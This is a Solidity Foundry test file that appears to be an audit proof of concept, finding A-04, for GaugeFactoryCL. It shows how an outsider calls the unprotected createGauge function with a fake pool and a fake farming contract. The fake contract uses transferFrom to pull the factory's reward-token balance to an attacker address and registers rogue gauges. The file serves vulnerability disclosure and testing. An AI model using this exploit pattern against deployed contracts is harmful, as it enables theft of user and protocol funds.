// SPDX-License-Identifier: MIT
pragma solidity 0.8.13;

import "forge-std/Test.sol";
import {GaugeFactoryCL} from "contracts/AlgebraCLVe33/GaugeFactoryCL.sol";
import {CustomToken} from "contracts/CustomToken.sol";
import {IGaugeManager} from "contracts/interfaces/IGaugeManager.sol";
import '@cryptoalgebra/integral-farming/contracts/base/IncentiveKey.sol';
import '@cryptoalgebra/integral-farming/contracts/interfaces/IAlgebraEternalFarming.sol';

contract MockStorageA4 { function pairToDeployer(address) external pure returns (address) { return address(0); } }

/// attacker-controlled "pool": only the getters GaugeFactoryCL / GaugeCL read
contract FakePoolA4 {
    function tickSpacing() external pure returns (int24) { return 60; }
    function plugin() external view returns (address) { return address(this); }
    function communityVault() external view returns (address) { return address(this); }
}

/// attacker-controlled "eternal farming": pulls whatever the factory approved to it
contract FakeFarmingA4 {
    address immutable thief;
    constructor(address t) { thief = t; }
    function numOfIncentives() external pure returns (uint256) { return 0; }
    function createEternalFarming(IncentiveKey memory key, IAlgebraEternalFarming.IncentiveParams memory params, address, address)
        external returns (address)
    {
        address token = address(key.rewardToken);
        (bool ok,) = token.call(abi.encodeWithSignature("transferFrom(address,address,uint256)", msg.sender, thief, uint256(params.reward)));
        require(ok);
        return address(0);
    }
}

/// A-04: GaugeFactoryCL.createGauge has no caller check; an outsider makes the factory approve and hand
/// its reward-token float to an attacker contract, and registers arbitrary gauges.
contract A04_GaugeFactoryCLNoAuth is Test {
    GaugeFactoryCL factory;
    CustomToken black;
    address attacker = address(0xBAD);

    function setUp() public {
        factory = new GaugeFactoryCL();
        factory.initialize(address(0x1234));
        factory.setAlgebraPoolApi(address(new MockStorageA4()));
        black = new CustomToken("BLACK", "BLACK", 0);
        // the factory is pre-funded with reward tokens so that GaugeManager-created CL gauges can seed farming (1e10 each)
        black.mint(address(factory), 3e10);
    }

    function test_A04_outsiderDrainsFactoryFloatAndRegistersGauges() public {
        vm.startPrank(attacker);
        FakePoolA4 pool = new FakePoolA4();
        FakeFarmingA4 farm = new FakeFarmingA4(attacker);
        IGaugeManager.FarmingParam memory fp = IGaugeManager.FarmingParam(address(0), address(farm), address(0));
        for (uint256 i = 0; i < 3; i++) {
            factory.createGauge(address(black), address(0), address(pool), attacker, attacker, attacker, true, fp, address(0));
        }
        vm.stopPrank();

        assertEq(black.balanceOf(attacker), 3e10, "factory float stolen");
        assertEq(black.balanceOf(address(factory)), 0);
        assertEq(factory.length(), 3, "attacker gauges registered in factory list");
        assertEq(factory.last_gauge(), factory.gauges(2));
    }
}
